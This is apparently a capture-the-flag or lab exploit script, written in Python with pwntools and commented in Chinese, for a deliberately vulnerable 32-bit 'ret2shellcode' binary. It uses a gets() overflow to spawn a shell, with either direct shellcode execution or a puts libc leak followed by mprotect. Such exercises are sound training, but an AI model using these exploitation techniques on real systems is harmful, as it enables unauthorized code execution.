#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2shellcode
============================
目标: ./ret2shellcode   (32 位 ELF, NX 关闭, 无 Canary, 无 PIE)

----
    python3 ret2shellcode_exp.py
    python3 ret2shellcode_exp.py --cmd "id"
    python3 ret2shellcode_exp.py --libc ./libc-2.23.so
"""
import argparse
import sys
from pathlib import Path

from pwn import ELF, asm, context, p32, process, shellcraft, u32

from exp_common import finish, layout, measure_offset, show_checksec, step

context.log_level = "warn"

BIN = "./ret2shellcode"
EXPECT_OFFSET = 112
OFFSET_REENTRY = 104              # 第二次进入 main (由 ret 进入) 时的偏移
BUF2 = 0x0804A080
COPY_LEN = 100

LIBC_CANDIDATES = [
    "/lib32/libc.so.6",
    "/lib/i386-linux-gnu/libc.so.6",
    "/lib/libc.so.6",
    "/usr/lib32/libc.so.6",
]


def load_libc(path=None) -> ELF:
    if path:
        return ELF(path, checksec=False)
    for cand in LIBC_CANDIDATES:
        if Path(cand).exists():
            return ELF(cand, checksec=False)
    raise SystemExit("找不到 32 位 libc, 请用 --libc 指定")


def build_shellcode() -> bytes:
    sc = asm(shellcraft.sh())
    print(f"shellcode ({len(sc)} 字节): {sc.hex()}")
    if len(sc) > COPY_LEN:
        raise SystemExit("shellcode 超过 strncpy 的 100 字节, 会被截断")
    for bad in (b"\x00", b"\x0a"):
        if bad in sc:
            raise SystemExit(f"shellcode 含有非法字节 {bad!r}")
    return sc


def page_executable(pid: int, addr: int) -> bool:
    """读子进程内存映射, 判断 addr 所在页是否可执行"""
    try:
        with open(f"/proc/{pid}/maps") as f:
            for line in f:
                rng, perms = line.split()[0], line.split()[1]
                lo, hi = (int(x, 16) for x in rng.split("-"))
                if lo <= addr < hi:
                    return "x" in perms
    except OSError:
        pass
    return False


def main() -> int:
    parser = argparse.ArgumentParser(description="ret2shellcode exp")
    parser.add_argument("--cmd", help="拿到 shell 后自动执行的命令 (省略则进入交互)")
    parser.add_argument("--libc", help="libc.so.6 路径 (mprotect 分支使用)")
    args = parser.parse_args()

    elf = ELF(BIN, checksec=False)
    if elf.symbols["buf2"] != BUF2:
        print(f"! buf2 地址变化: {elf.symbols['buf2']:#x}")
        return 2

    step(1, "检查保护机制")
    show_checksec(elf)
    print("-> 程序请求可执行栈 (GNU_STACK=RWE), 数据段是 RW")
    print("-> 无 PIE / 无 canary: 可以覆盖返回地址, 也可以写死 buf2 的地址")

    step(2, "定位漏洞并实测偏移")
    print("main 里先 gets(&buf), 再 strncpy(buf2, &buf, 0x64):")
    print("  0x0804858c  lea  eax, [esp+0x1c]   ; buf")
    print("  0x08048593  call gets@plt           ; 栈溢出")
    print("  0x080485a8  mov  [esp], 0x804a080   ; buf2")
    print("  0x080485af  call strncpy@plt        ; 把前 100 字节拷到 buf2")
    off = measure_offset(BIN) or EXPECT_OFFSET
    if off != EXPECT_OFFSET:
        print(f"! 实测偏移 {off} 与预期 {EXPECT_OFFSET} 不一致")
        return 2

    step(3, "检查 buf2 所在页是否可执行")
    sc = build_shellcode()
    p = process(BIN)
    p.recvuntil(b"No system for you this time !!!")
    executable = page_executable(p.pid, BUF2)
    print(f"buf2 = {BUF2:#x}")
    print(f"/proc/{p.pid}/maps 显示该页可执行: {executable}")
    if executable:
        print("-> 走经典 ret2shellcode: 直接返回到 buf2")
    else:
        print("-> 该页不可执行 (现代内核不再让数据段可执行)")
        print("-> 改为: 先 mprotect 把它改成 RWX, 再跳过去执行 shellcode")

    if executable:
        step(4, "构造 payload")
        payload = sc.ljust(off, b"A") + p32(BUF2)
        layout(payload, off, [
            (0, len(sc), "shellcode (会被 strncpy 拷到 buf2)"),
            (len(sc), off - len(sc), "填充"),
            (off, 4, f"返回地址 = buf2 = {BUF2:#x}"),
        ])

        step(5, "发送并验证")
        p.sendline(payload)
        return finish(p, args.cmd)

    # ---------------- 现代内核分支: 泄漏 libc -> mprotect -> buf2 ----------------
    libc = load_libc(args.libc)
    puts_plt, puts_got = elf.plt["puts"], elf.got["puts"]
    main_addr = elf.symbols["main"]
    page = BUF2 & ~0xFFF

    step(4, "构造第一段 payload: 泄漏 libc 基址")
    payload1 = b"A" * off + p32(puts_plt) + p32(main_addr) + p32(puts_got)
    print(f"puts@plt = {puts_plt:#x}, puts@got = {puts_got:#x}, main = {main_addr:#x}")
    layout(payload1, off, [
        (0, off, "填充"),
        (off, 4, f"puts@plt = {puts_plt:#x}"),
        (off + 4, 4, f"puts 的返回地址 = main = {main_addr:#x}  (再来一次 gets)"),
        (off + 8, 4, f"puts 的参数 = puts@got = {puts_got:#x}"),
    ])

    step(5, "发送第一段, 泄漏 libc 基址")
    p.sendline(payload1)
    p.recvuntil(b"bye bye ~")          # main 在 gets 之后打印的固定串
    leak = p.recv(4)
    puts_addr = u32(leak)
    libc_base = puts_addr - libc.symbols["puts"]
    print(f"泄漏到的 puts 真实地址 = {puts_addr:#x}")
    print(f"libc 中 puts 的偏移    = {libc.symbols['puts']:#x}")
    print(f"-> libc 基地址 = {libc_base:#x}")
    p.recvuntil(b"!!!")                # 吃掉 GOT 剩余字节和第二段提示

    step(6, "构造第二段 payload: mprotect + 返回 buf2")
    mprotect = libc_base + libc.symbols["mprotect"]
    payload2 = sc.ljust(OFFSET_REENTRY, b"A")
    payload2 += p32(mprotect) + p32(BUF2)
    payload2 += p32(page) + p32(0x1000) + p32(7)
    print(f"mprotect = {mprotect:#x}")
    layout(payload2, OFFSET_REENTRY, [
        (0, len(sc), "shellcode (strncpy 会拷到 buf2)"),
        (len(sc), OFFSET_REENTRY - len(sc), "填充 (第二次进入 main, 偏移 104)"),
        (OFFSET_REENTRY, 4, f"mprotect = {mprotect:#x}"),
        (OFFSET_REENTRY + 4, 4, f"mprotect 返回地址 = buf2 = {BUF2:#x}"),
        (OFFSET_REENTRY + 8, 4, f"参数1: 页起始 = {page:#x}"),
        (OFFSET_REENTRY + 12, 4, "参数2: 长度 = 0x1000"),
        (OFFSET_REENTRY + 16, 4, "参数3: 权限 = 7 (RWX)"),
    ])

    step(7, "发送第二段并验证")
    p.sendline(payload2)
    return finish(p, args.cmd)


if __name__ == "__main__":
    sys.exit(main())
